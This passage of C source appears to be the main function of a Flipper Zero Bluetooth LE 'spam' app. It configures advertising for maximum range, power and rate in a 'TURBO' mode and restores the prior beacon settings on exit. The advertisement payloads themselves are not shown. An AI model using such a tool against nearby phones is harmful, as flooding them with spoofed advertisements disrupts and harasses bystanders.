    SpamApp* app = malloc(sizeof(SpamApp));
    memset(app, 0, sizeof(SpamApp));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);

    app->radio_ok = furi_hal_bt_is_alive();

    /* Public address type = max range, no ESP32 needed */
    app->base_config.adv_channel_map    = GapAdvChannelMapAll;
    app->base_config.adv_power_level   = GapAdvPowerLevel_6dBm;
    app->base_config.address_type      = GapAddressTypePublic;
    app->base_config.min_adv_interval_ms = 20;
    app->base_config.max_adv_interval_ms = 30;
    make_random_address(app->base_config.address);

    app->power     = 0;
    app->intensity = 3; /* TURBO */
    app->mode      = 1;

    app->notification = furi_record_open(RECORD_NOTIFICATION);

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    app->anim_timer = furi_timer_alloc(anim_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(app->anim_timer, 100);

    while(!app->exiting) {
        furi_delay_ms(100);
    }

    furi_timer_stop(app->anim_timer);
    furi_timer_free(app->anim_timer);

    stop_spam(app);

    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    if(prev_ptr) furi_hal_bt_extra_beacon_set_config(&prev_cfg);
    furi_hal_bt_extra_beacon_set_data(prev_data, prev_len);
    if(prev_active) furi_hal_bt_extra_beacon_start();

    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
